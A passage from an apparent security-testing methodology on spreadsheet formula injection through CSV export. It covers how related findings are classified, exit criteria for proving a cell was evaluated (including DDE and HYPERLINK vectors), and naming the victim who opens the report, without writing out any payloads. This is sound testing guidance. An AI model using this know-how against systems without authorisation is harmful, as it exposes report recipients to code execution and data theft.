| The formula landing in an HTML sink rather than a cell | `xss` |
| The HYPERLINK target used as a redirect for another chain | `open-redirect` |
| A leaked credential inside the exported sheet | The credential class for the target; this file proves the cell executed |
| A vulnerable spreadsheet client itself | Out of scope unless the program includes third-party client CVEs |

This file keeps the spreadsheet sink, its evaluators, and the evidence that an
evaluator ran the cell. Do not duplicate the upload parser, the general
stored-value model, or the log-structure class here.

## Exit criteria and summary

- The cell bytes are recorded, or a clean pass names the exact escaping defense.
- An evaluator is named and shown acting on the cell, or the negative is recorded.
- The victim is named: role, columns, schedule, recipient group.
- For DDE, the build and the prompt are quoted or the claim is downgraded.
- Baseline, proof, and the benign-value control are bound to the finding.

Any export button serializes values the application does not fully control into
a language a client will evaluate. Treat every cell as a program fragment until
the exporter proves otherwise, and remember that the same cell can wait in a
database for months before a different report opens it. A CSV is not a
spreadsheet until it is opened; the finding is the opener, the program, and the
data the program can reach.
